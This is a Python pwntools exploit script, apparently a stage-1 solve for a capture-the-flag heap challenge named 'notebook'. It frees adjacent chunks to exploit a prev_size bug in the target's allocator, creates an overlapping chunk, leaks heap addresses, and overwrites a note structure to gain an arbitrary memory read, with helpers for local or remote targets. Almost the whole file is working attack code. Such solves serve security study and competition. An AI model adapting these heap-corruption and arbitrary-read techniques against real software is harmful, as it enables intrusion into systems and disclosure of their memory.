#!/usr/bin/env python3
# Fixed stage-1 exploit/dev helper for pwn/notebook.
# Usage:
#   LOG=debug python3 solve_notebook_stage1_fixed.py ./prob
#   python3 solve_notebook_stage1_fixed.py HOST PORT
from pwn import *
import sys, os

context.log_level = os.getenv('LOG', 'debug')
context.arch = 'amd64'
BIN = './prob'


def start():
    global BIN
    if len(sys.argv) == 2:
        BIN = sys.argv[1]
        return process(BIN)
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(BIN)

p = start()

# IMPORTANT I/O rule:
# Every high-level helper consumes the trailing "cmd > " prompt before returning.
# Therefore cmd() must NOT call sendlineafter("cmd > "), otherwise the next call
# waits for a prompt that was already consumed.
p.recvuntil(b'cmd > ')


def cmd(c):
    p.sendline(str(c).encode() if isinstance(c, int) else c)


def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)


def switch(i):
    cmd(0)
    sla(b'Book: ', i)
    p.recvuntil(b'cmd > ')


def write_note(slot, size, data):
    cmd(1)
    sla(b'slot: ', slot)
    sla(b'size: ', size)
    p.sendafter(b'data: ', data)
    p.recvuntil(b'cmd > ')


def erase(slot):
    cmd(3)
    sla(b'slot: ', slot)
    p.recvuntil(b'cmd > ')


def read_note(slot):
    cmd(2)
    sla(b'slot: ', slot)
    return p.recvuntil(b'\ncmd > ', drop=True)


def discard_book():
    cmd(4)
    p.recvuntil(b'cmd > ')


def p64x(x):
    return p64(x & 0xffffffffffffffff)


def u64x(b):
    return u64(b.ljust(8, b'\x00'))

# fixed layout chosen for the overlap
A_USZ = 0xf0       # block 0x100
B_USZ = 0x400      # block 0x410
C_USZ = 0xf0       # block 0x100
OVL_USZ = 0xa10    # block 0xa20 = A + 2*B + C
BOOK1_OFF_IN_OVL = 0x610
TOP_OFF_IN_OVL   = 0x970
TOP_CURR_NORMAL  = 0x4000000 - 0xc90 + 1


def make_overlap():
    switch(0)
    write_note(0, A_USZ, b'A' * A_USZ)
    write_note(1, B_USZ, b'B' * B_USZ)
    write_note(2, C_USZ, b'C' * C_USZ)

    # book1 is the victim object placed after C.
    switch(1)
    write_note(0, 0x20, b'D0' * 0x10)
    write_note(1, 0x20, b'D1' * 0x10)

    switch(0)
    erase(0)       # free A
    erase(1)       # free B => consolidate A+B, but C->priv_size = B_size (bug)
    erase(2)       # free C => backward consolidate wrongly, chunk overlaps book1

    # Partial read: one byte is enough; most of the overlapped book1 remains intact.
    write_note(0, OVL_USZ, b'Z')
    leak = read_note(0)

    if len(leak) < BOOK1_OFF_IN_OVL + 16:
        log.failure(f'overlap leak too short: {len(leak)=}')
        log.info(leak[:0x100].hex())
        p.interactive()
        raise SystemExit

    d0_ptr = u64x(leak[BOOK1_OFF_IN_OVL + 8 : BOOK1_OFF_IN_OVL + 16])
    heap_base = d0_ptr - 0xc40
    curr_top = heap_base + 0xc90
    log.success(f'book1 note0 data = {hex(d0_ptr)}')
    log.success(f'Cage heap base   = {hex(heap_base)}')
    log.success(f'Cage current top = {hex(curr_top)}')
    return heap_base, curr_top


heap_base, curr_top = make_overlap()


def refill_overlap(book1_payload: bytes = b'', top_curr: int = TOP_CURR_NORMAL):
    """Rewrite the overlapped 0xa10 chunk. book1_payload starts at book1->notes[0]."""
    buf = bytearray(b'P' * OVL_USZ)

    # Keep book1 chunk header sane. The first 0x10 bytes here are the chunk header
    # immediately before book1->notes[0].
    buf[0x600:0x608] = p64x(0x100)
    buf[0x608:0x610] = p64x(0x311)

    # Corrupt book1->notes[0..] as requested.
    buf[BOOK1_OFF_IN_OVL:BOOK1_OFF_IN_OVL + len(book1_payload)] = book1_payload

    # Keep / control the real top chunk header after d0/d1.
    buf[TOP_OFF_IN_OVL:TOP_OFF_IN_OVL + 8] = p64x(0x30)
    buf[TOP_OFF_IN_OVL + 8:TOP_OFF_IN_OVL + 16] = p64x(top_curr)

    switch(0)
    erase(0)
    write_note(0, OVL_USZ, bytes(buf))


def set_book1_slot0(addr: int, size: int):
    refill_overlap(p64x(size) + p64x(addr))


def arb_read(addr: int, size: int) -> bytes:
    set_book1_slot0(addr, size)
    switch(1)
    return read_note(0)

# Demo arbitrary read: read back book0's first Note entry from custom heap.
book0_payload = heap_base + 0x10
log.info(f'demo read @ {hex(book0_payload)}')
print(arb_read(book0_payload, 0x40).hex())

# Local-only convenience: if pwntools can read process maps, show useful bases.
if hasattr(p, 'libs') and not isinstance(p, tubes.remote.remote):
    libs = p.libs()
    log.info('local maps:')
    for k, v in libs.items():
        if k.endswith('/prob') or 'libc.so' in k or 'ld-linux' in k:
            log.info(f'  {k}: {hex(v)}')

p.interactive()
